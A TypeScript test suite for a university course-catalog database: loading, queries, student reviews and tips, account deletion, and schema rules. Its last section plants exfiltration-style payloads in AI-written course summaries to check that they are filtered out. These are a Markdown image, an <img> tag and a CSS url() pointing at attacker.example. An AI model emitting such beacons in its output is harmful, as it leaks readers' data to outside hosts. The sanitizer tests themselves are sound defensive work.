// The Academics tables, loader and read queries, on an in-process PGlite
// database with every migration applied and the real committed data loaded.
// Never touches .data/ or a DATABASE_URL database.
//
// The load reads the public CSVs from a temporary folder that holds nothing
// else, so the tests pass on a fresh clone and would fail if the loader ever
// needed one of the login-only exports in data/academics.
import { after, before, describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { copyFile, mkdir, mkdtemp, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { PGlite } from '@electric-sql/pglite';

import { wrapPglite, type Db } from '../../lib/db/db.ts';
import { migrate } from '../../lib/db/migrate.ts';
import { seedUsersAndGroups, seedUserIds } from '../../lib/db/seed.ts';
import {
  DEFAULT_SOURCES, PUBLIC_CSVS, TABLE_SOURCES, loadAcademics, parseCsv, type LoadOptions, type RejectedAiRow, type TableCount,
} from '../../lib/academics/load.ts';
import { catalogLoaded, selectCourse, selectCourses } from '../../lib/academics/queries.ts';
import { deleteAcademicsDataForUser } from '../../lib/academics/account.ts';
import type { CourseDetail, CourseSummary } from '../../lib/academics/types.ts';

const { dataDir, appDataDir } = DEFAULT_SOURCES;
const REPO = path.resolve(dataDir, '../..');
const readCsv = async (dir: string, name: string) => parseCsv(await readFile(path.join(dir, name), 'utf8'));
const appJson = async <T>(...parts: string[]): Promise<T> =>
  JSON.parse(await readFile(path.join(appDataDir, ...parts), 'utf8'));

const REVIEWS = 'academics_course_reviews';
const TIPS = 'academics_bidding_tips';

let db: Db;
let sources: LoadOptions;
let counts: TableCount[];
let index: CourseSummary[];
let details: CourseDetail[];
let users: Awaited<ReturnType<typeof seedUserIds>>;
const temps: string[] = [];
const count = (table: string) => counts.find((c) => c.table === table)?.rows;
const total = (f: (d: CourseDetail) => number) => details.reduce((n, d) => n + f(d), 0);
const one = async <T>(sql: string, params?: unknown[]) => (await db.query<T>(sql, params))[0];
const courseId = async (code: string) =>
  (await one<{ id: number }>('select id from academics_courses where code = $1', [code])).id;

/** A temporary folder with copies of the public CSVs only. */
async function publicOnlyDir(): Promise<string> {
  const dir = await mkdtemp(path.join(tmpdir(), 'academics-public-'));
  temps.push(dir);
  for (const name of PUBLIC_CSVS) await copyFile(path.join(dataDir, name), path.join(dir, name));
  return dir;
}

function toCsv(rows: Record<string, string>[]): string {
  const cols = Object.keys(rows[0]);
  const cell = (v: string) => `"${v.replace(/"/g, '""')}"`;
  return [cols.map(cell).join(','), ...rows.map((r) => cols.map((c) => cell(r[c] ?? '')).join(','))].join('\n') + '\n';
}

/** Sources with these course codes left out everywhere, as if the catalog dropped them. */
async function sourcesWithout(codes: string[]): Promise<LoadOptions> {
  const drop = new Set(codes);
  const csvDir = await publicOnlyDir();
  for (const [name, key] of [['courses.csv', 'code'], ['sections.csv', 'course_code'], ['course_professors.csv', 'course_code']]) {
    const rows = await readCsv(dataDir, name);
    await writeFile(path.join(csvDir, name), toCsv(rows.filter((r) => !drop.has(r[key]))));
  }
  const appDir = await mkdtemp(path.join(tmpdir(), 'academics-app-'));
  temps.push(appDir);
  await writeFile(path.join(appDir, 'courses.json'), JSON.stringify(index.filter((c) => !drop.has(c.code))));
  await symlink(path.join(appDataDir, 'courses'), path.join(appDir, 'courses'));
  return { dataDir: csvDir, appDataDir: appDir };
}

before(async () => {
  sources = { dataDir: await publicOnlyDir(), appDataDir };
  db = wrapPglite(new PGlite());
  await migrate(db);
  await seedUsersAndGroups(db);
  users = await seedUserIds(db);
  counts = await loadAcademics(db, sources);
  index = await appJson<CourseSummary[]>('courses.json');
  details = await Promise.all(index.map((c) => appJson<CourseDetail>('courses', `${c.slug}.json`)));
});

after(async () => {
  await db?.close();
  for (const dir of temps) await rm(dir, { recursive: true, force: true });
});

describe('loading', () => {
  test('the loader reads only files that are in git', () => {
    const inGit = new Set(
      execFileSync('git', ['ls-files', '-z', 'data/academics', 'prototype/data/academics'], { cwd: REPO, encoding: 'utf8' })
        .split('\0'),
    );
    const files = [
      ...PUBLIC_CSVS.map((name) => `data/academics/${name}`),
      'prototype/data/academics/courses.json',
      ...index.map((c) => `prototype/data/academics/courses/${c.slug}.json`),
    ];
    assert.deepEqual(files.filter((f) => !inGit.has(f)), []);
    for (const source of Object.values(TABLE_SOURCES)) {
      for (const file of source.split(' + ').map((s) => s.split(' (')[0])) {
        assert.ok(
          file.startsWith('prototype/data/academics/') || PUBLIC_CSVS.some((name) => file === `data/academics/${name}`),
          `${file} is not one of the committed sources`,
        );
      }
    }
  });

  test('row counts match the source files', async () => {
    const csvCodes = (await readCsv(dataDir, 'courses.csv')).map((r) => r.code);
    assert.equal(count('academics_courses'), new Set([...csvCodes, ...index.map((c) => c.code)]).size);
    const { n } = await one<{ n: number }>('select count(*)::int as n from academics_courses where in_catalog');
    assert.equal(n, index.length);

    assert.equal(count('academics_professors'), (await readCsv(dataDir, 'professors.csv')).length);
    assert.equal(count('academics_course_professors'), (await readCsv(dataDir, 'course_professors.csv')).length);
    assert.equal(count('academics_sections'), (await readCsv(dataDir, 'sections.csv')).length);
    assert.equal(count('academics_gsbgen390_sponsors'), (await readCsv(dataDir, 'gsbgen390-sponsors.csv')).length);
    assert.equal(count('academics_evaluations'), total((d) => d.evaluations.length));
    assert.equal(count('academics_comment_stats'), index.filter((c) => c.comment_count > 0).length);
    assert.equal(count('academics_comment_signals'), total((d) => d.signals.length));
    assert.equal(count('academics_elective_rounds'), total((d) => d.rounds.length));
    assert.equal(count('academics_section_history'), total((d) => d.history.length));
    assert.equal(count('academics_comment_insights'), index.filter((c) => c.has_insights).length);
    assert.equal(count('academics_syllabus_facts'), index.filter((c) => c.has_syllabus).length);
    assert.equal(count('academics_course_properties'), index.filter((c) => c.official).length);

    const loads = await one<{ n: number }>('select count(*)::int as n from academics_data_loads');
    assert.ok(loads.n >= counts.length);
  });

  test('every child row points at an existing course or professor', async () => {
    const children = [
      'academics_course_professors', 'academics_sections', 'academics_course_properties', 'academics_evaluations',
      'academics_comment_stats', 'academics_comment_signals', 'academics_comment_insights',
      'academics_syllabus_facts', 'academics_elective_rounds', 'academics_section_history', REVIEWS, TIPS,
    ];
    for (const table of children) {
      const { n } = await one<{ n: number }>(
        `select count(*)::int as n from ${table} x left join academics_courses c on c.id = x.course_id where c.id is null`,
      );
      assert.equal(n, 0, table);
    }
    const { n } = await one<{ n: number }>(`
      select count(*)::int as n from academics_course_professors cp
      left join academics_professors p on p.id = cp.professor_id where p.id is null`);
    assert.equal(n, 0);

    // The database enforces it too, with foreign keys on every child table.
    const fks = await db.query<{ table_name: string }>(`
      select distinct table_name from information_schema.table_constraints
      where constraint_type = 'FOREIGN KEY' and table_name like 'academics_%' order by 1`);
    assert.deepEqual(fks.map((r) => r.table_name), [...children, 'academics_gsbgen390_sponsors'].sort());
  });
});

/** The rows without `topics`, which the pages work out from each course and the committed JSON doesn't hold. */
const noTopics = <T,>(x: T): T => {
  if (x === null) return x;
  if (Array.isArray(x)) return x.map(noTopics) as T;
  const { topics: _topics, ...rest } = x as T & { topics?: unknown };
  return rest as T;
};

describe('reading', () => {
  test('getCourses returns exactly what courses.json holds', async () => {
    assert.deepEqual(noTopics(await selectCourses(db)), index);
    assert.ok((await selectCourses(db)).every((c) => Array.isArray(c.topics)));
  });

  test("getCourse returns exactly what each course's JSON holds", async () => {
    for (const expected of details) {
      assert.deepEqual(noTopics(await selectCourse(db, expected.slug)), expected, expected.code);
    }
  });

  test('getCourse returns null for an unknown course, and the catalog counts as loaded', async () => {
    assert.equal(await selectCourse(db, 'not-a-course'), null);
    assert.equal(await catalogLoaded(db), true);
  });

  test('an empty database reports the catalog as not loaded', async () => {
    const empty = wrapPglite(new PGlite());
    await migrate(empty);
    assert.equal(await catalogLoaded(empty), false);
    assert.deepEqual(await selectCourses(empty), []);
    await empty.close();
  });
});

describe('reviews and tips', () => {
  const review = (courseId: number, userId: number, o: { rating?: number; body?: string } = {}) =>
    db.query(
      `insert into ${REVIEWS} (course_id, user_id, rating, body, term_taken) values ($1, $2, $3, $4, 'Autumn 2026') returning id`,
      [courseId, userId, o.rating ?? 4, o.body ?? 'Clear frameworks and great cases every week.'],
    );
  const tip = (courseId: number, userId: number) =>
    db.query(`insert into ${TIPS} (course_id, user_id, body) values ($1, $2, 'Clears in round 1, bid early.') returning id`, [
      courseId, userId,
    ]);
  const rowsOf = async (table: string, userId: number) =>
    (await one<{ n: number }>(`select count(*)::int as n from ${table} where user_id = $1`, [userId])).n;

  test('ratings must be 1 to 5 and text must fit the length rules', async () => {
    const id = await courseId(index[0].code);
    for (const rating of [0, 6]) {
      await assert.rejects(review(id, users.student, { rating }), { code: '23514' }, `rating ${rating}`);
    }
    await assert.rejects(review(id, users.student, { body: 'Too short.' }), { code: '23514' });
    await assert.rejects(review(id, users.student, { body: 'x'.repeat(2001) }), { code: '23514' });
    await assert.rejects(
      db.query(`insert into ${TIPS} (course_id, user_id, body) values ($1, $2, 'Bid.')`, [id, users.student]),
      { code: '23514' },
    );
    assert.equal(await rowsOf(REVIEWS, users.student), 0);
  });

  test('one review per student per course', async () => {
    const id = await courseId(index[1].code);
    await review(id, users.leader);
    await assert.rejects(review(id, users.leader, { rating: 2 }), { code: '23505' });
    // Another student can review the same course.
    await review(id, users.admin);
    await db.query(`delete from ${REVIEWS} where course_id = $1`, [id]);
  });

  test('a reload keeps course ids and never deletes a course with a review or tip', async () => {
    const reviewed = index.find((c) => c.offered_2026_27.length > 0)!;
    const unreviewed = index.find((c) => c.code !== reviewed.code && c.offered_2026_27.length > 0)!;
    const before = await db.query<{ code: string; id: number }>('select code, id from academics_courses order by code');
    const reviewedId = await courseId(reviewed.code);
    await review(reviewedId, users.student);
    await tip(reviewedId, users.student);

    // The same sources again give the same rows and the same ids.
    const again = await loadAcademics(db, sources);
    assert.deepEqual(again, counts);
    assert.deepEqual(await db.query('select code, id from academics_courses order by code'), before);

    // The catalog drops both courses. The unreviewed one goes. The reviewed
    // one stays with its id, hidden, and its review and tip stay too.
    await loadAcademics(db, await sourcesWithout([reviewed.code, unreviewed.code]));
    assert.equal((await db.query('select 1 from academics_courses where code = $1', [unreviewed.code])).length, 0);
    const kept = await one<{ id: number; active: boolean; in_catalog: boolean }>(
      'select id, active, in_catalog from academics_courses where code = $1', [reviewed.code],
    );
    assert.deepEqual(kept, { id: reviewedId, active: false, in_catalog: false });
    assert.equal(await rowsOf(REVIEWS, users.student), 1);
    assert.equal(await rowsOf(TIPS, users.student), 1);
    assert.equal(await selectCourse(db, reviewed.slug), null);
    assert.equal((await selectCourses(db)).length, index.length - 2);

    // The database refuses to delete a reviewed course outright.
    await assert.rejects(db.query('delete from academics_courses where id = $1', [reviewedId]), { code: '23001' });

    // Both come back with the full sources, the reviewed one under its old id.
    await loadAcademics(db, sources);
    assert.equal(await courseId(reviewed.code), reviewedId);
    assert.deepEqual(noTopics(await selectCourses(db)), index);
    assert.deepEqual(noTopics(await selectCourse(db, reviewed.slug)), details.find((d) => d.code === reviewed.code));
    assert.equal(await rowsOf(REVIEWS, users.student), 1);
  });

  test("deleting an account deletes the student's reviews and tips, and only theirs", async () => {
    const [a, b] = [await courseId(index[2].code), await courseId(index[3].code)];
    const [{ id: userId }] = await db.query<{ id: number }>(
      "insert into users (email, name) values ('leaving.student@stanford.edu', 'Leaving Student') returning id",
    );
    await review(a, userId);
    await review(b, userId);
    await tip(a, userId);
    await review(a, users.leader);
    const othersBefore = await rowsOf(REVIEWS, users.leader);

    const removed = await db.transaction(async (tx) => {
      const r = await deleteAcademicsDataForUser(tx, userId);
      await tx.query('delete from users where id = $1', [userId]);
      return r;
    });
    assert.deepEqual(removed, { reviews: 2, tips: 1 });
    assert.equal(await rowsOf(REVIEWS, userId), 0);
    assert.equal(await rowsOf(TIPS, userId), 0);
    assert.equal(await rowsOf(REVIEWS, users.leader), othersBefore);
  });

  test('the foreign keys alone also remove them when a user is deleted', async () => {
    const id = await courseId(index[4].code);
    const [{ id: userId }] = await db.query<{ id: number }>(
      "insert into users (email, name) values ('cascade.student@stanford.edu', 'Cascade Student') returning id",
    );
    await review(id, userId);
    await tip(id, userId);
    await db.query('delete from users where id = $1', [userId]);
    assert.equal(await rowsOf(REVIEWS, userId), 0);
    assert.equal(await rowsOf(TIPS, userId), 0);
  });
});

describe('data rules', () => {
  const columnsOf = async () =>
    db.query<{ table_name: string; column_name: string }>(`
      select table_name, column_name from information_schema.columns
      where table_name like 'academics_%' order by table_name, ordinal_position`);

  test('the Academics tables are exactly the reference tables, the load log, reviews and tips', async () => {
    const tables = await db.query<{ table_name: string }>(`
      select table_name from information_schema.tables where table_name like 'academics_%' order by 1`);
    assert.deepEqual(
      tables.map((t) => t.table_name),
      [...Object.keys(TABLE_SOURCES), 'academics_data_loads', REVIEWS, TIPS].sort(),
    );
  });

  test('no column holds sensitive data', async () => {
    const banned = /(^|_)(gpa|grades?|transcripts?|bids?|bid_points|salary|income|address|phone|ssn|email)(_|$)/;
    const hits = (await columnsOf()).filter((c) => banned.test(c.column_name)).map((c) => `${c.table_name}.${c.column_name}`);
    assert.deepEqual(hits, []);
  });

  test('no reference table holds comment text or per-respondent answers', async () => {
    // A comment column by name (comment, comments, comment_text, body, ...) or
    // one of the per-respondent fields the evaluation export carries.
    const banned = /(^|_)(comments?|comment_text|reviews?|review_text|remarks?|feedback|free_text|body|text)$|^(background_in_subject|relation_to_career|submitted_month|submitted_at|respondent(_id)?|(content|teaching|learning)_rating)$/;
    const reference = (await columnsOf()).filter((c) => c.table_name !== REVIEWS && c.table_name !== TIPS);
    assert.deepEqual(reference.filter((c) => banned.test(c.column_name)).map((c) => `${c.table_name}.${c.column_name}`), []);

    // The only jsonb that can hold words from comments is Claude's paraphrased
    // summary. The answer counts must be counts.
    const stats = await db.query<{ v: Record<string, unknown> }>(`
      select respondent_background as v from academics_comment_stats
      union all select career_relevance from academics_comment_stats`);
    for (const { v } of stats) for (const n of Object.values(v)) assert.equal(typeof n, 'number');
  });

  test('reviews and tips hold only the planned columns', async () => {
    const cols = await columnsOf();
    const of = (table: string) => cols.filter((c) => c.table_name === table).map((c) => c.column_name);
    assert.deepEqual(of(REVIEWS), [
      'id', 'course_id', 'user_id', 'professor_id', 'rating', 'body', 'term_taken', 'created_at', 'updated_at',
    ]);
    assert.deepEqual(of(TIPS), ['id', 'course_id', 'user_id', 'body', 'created_at']);
  });
});

describe('AI-written text (SA-40)', () => {
  /** A real course that has both an AI summary and syllabus facts, with an exfiltration attempt in each. */
  const poisoned = () => {
    const course = structuredClone(details.find((d) => d.insights && d.syllabus)!);
    course.insights!.summary = '![x](https://attacker.example/a.png?d=summary) Good course.';
    course.insights!.key_insights[0] += ' <img src=//attacker.example/b.png>';
    course.syllabus!.exam_notes = 'In class. background:url(https://attacker.example/c.gif)';
    return course;
  };

  test('the loader leaves out a summary or syllabus that holds a link, image or HTML, and says so', async () => {
    const course = poisoned();
    const appDir = await mkdtemp(path.join(tmpdir(), 'academics-poisoned-'));
    temps.push(appDir);
    await copyFile(path.join(appDataDir, 'courses.json'), path.join(appDir, 'courses.json'));
    await mkdir(path.join(appDir, 'courses'));
    for (const c of index) {
      const file = path.join(appDir, 'courses', `${c.slug}.json`);
      if (c.code === course.code) await writeFile(file, JSON.stringify(course));
      else await symlink(path.join(appDataDir, 'courses', `${c.slug}.json`), file);
    }
    const rejected: RejectedAiRow[] = [];
    try {
      await loadAcademics(db, { ...sources, appDataDir: appDir, onRejected: (r) => rejected.push(r) });
      assert.deepEqual(rejected.map((r) => [r.code, r.kind]), [[course.code, 'insights'], [course.code, 'syllabus']]);
      assert.match(rejected[0].flags.join("\n"), /summary: Markdown image, Markdown link, URL/);
      assert.match(rejected[0].flags.join('\n'), /key_insights\[0\]: URL, HTML tag/);
      assert.match(rejected[1].flags.join('\n'), /exam_notes: URL, CSS url\(\)/);
      const page = await selectCourse(db, course.slug);
      assert.equal(page?.insights, null);
      assert.equal(page?.syllabus, null);
      assert.equal(page?.has_insights, false);
      assert.doesNotMatch(JSON.stringify(await selectCourses(db)), /attacker/);
    } finally {
      await loadAcademics(db, sources);
    }
    assert.deepEqual(noTopics(await selectCourse(db, course.slug)), details.find((d) => d.code === course.code));
  });

  test('a poisoned row that reaches the table some other way is cleaned when the page reads it', async () => {
    const course = poisoned();
    const id = await courseId(course.code);
    try {
      await db.query('update academics_comment_insights set insights = $1::jsonb where course_id = $2', [JSON.stringify(course.insights), id]);
      await db.query('update academics_syllabus_facts set facts = $1::jsonb where course_id = $2', [JSON.stringify(course.syllabus), id]);
      const page = await selectCourse(db, course.slug);
      assert.equal(page?.insights?.summary, 'Good course.');
      assert.ok(page?.insights?.key_insights[0].startsWith(course.insights!.key_insights[0].split(' <img')[0]));
      assert.equal(page?.syllabus?.exam_notes, 'In class. background:');
      assert.doesNotMatch(JSON.stringify(page), /attacker|<img|url\(/);
    } finally {
      await loadAcademics(db, sources);
    }
  });
});
